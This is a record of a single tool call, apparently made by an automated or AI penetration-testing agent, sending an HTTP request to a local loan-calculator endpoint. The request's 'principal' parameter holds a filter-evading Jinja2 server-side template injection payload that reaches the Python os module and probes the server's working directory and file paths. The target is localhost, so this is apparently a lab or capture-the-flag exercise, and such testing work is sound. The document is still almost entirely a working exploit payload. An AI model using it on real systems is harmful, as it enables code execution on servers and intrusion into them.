# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw6XWA.-pXM_J7ojnEk0vZ0YmxM4Ok5UlI"},"max-body-size":400,"max-requests":10,"method":"GET","query":{"payment":"100","principal":"{{params(p)}}","term":"60"},"timeout":20,"url":"http://127.0.0.1:32971/total_loan_payments","variables":{"p":["{% set O = lipsum|attr(\"%c%cglobals%c%c\"%(95,95,95,95))|attr(\"get\")(\"os\") %}{% if O|attr(\"getcwd\")()|attr(\"startswith\")(\"/app\") %}1{% else %}0{% endif %}{% if O|attr(\"getcwd\")()|attr(\"startswith\")(\"/srv\") %}1{% else %}0{% endif %}{% if O|attr(\"getcwd\")()|attr(\"startswith\")(\"/usr\") %}1{% else %}0{% endif %}{% if O|attr(\"getcwd\")()|attr(\"startswith\")(\"/var\") %}1{% else %}0{% endif %}{% if O|attr(\"getcwd\")()|attr(\"startswith\")(\"/home\") %}1{% else %}0{% endif %}{% if O|attr(\"getcwd\")()|attr(\"startswith\")(\"/opt\") %}1{% else %}0{% endif %}{% if O|attr(\"path\")|attr(\"exists\")(\"/app\") %}1{% else %}0{% endif %}{% if O|attr(\"path\")|attr(\"exists\")(\"/usr/src/app/static\") %}1{% else %}0{% endif %}{% if O|attr(\"path\")|attr(\"exists\")(\"/srv/app/static\") %}1{% else %}0{% endif %}{% if O|attr(\"path\")|attr(\"exists\")(\"/opt/app/static\") %}1{% else %}0{% endif %}"]}},"identifier":"probe_cwd_bits"}
```

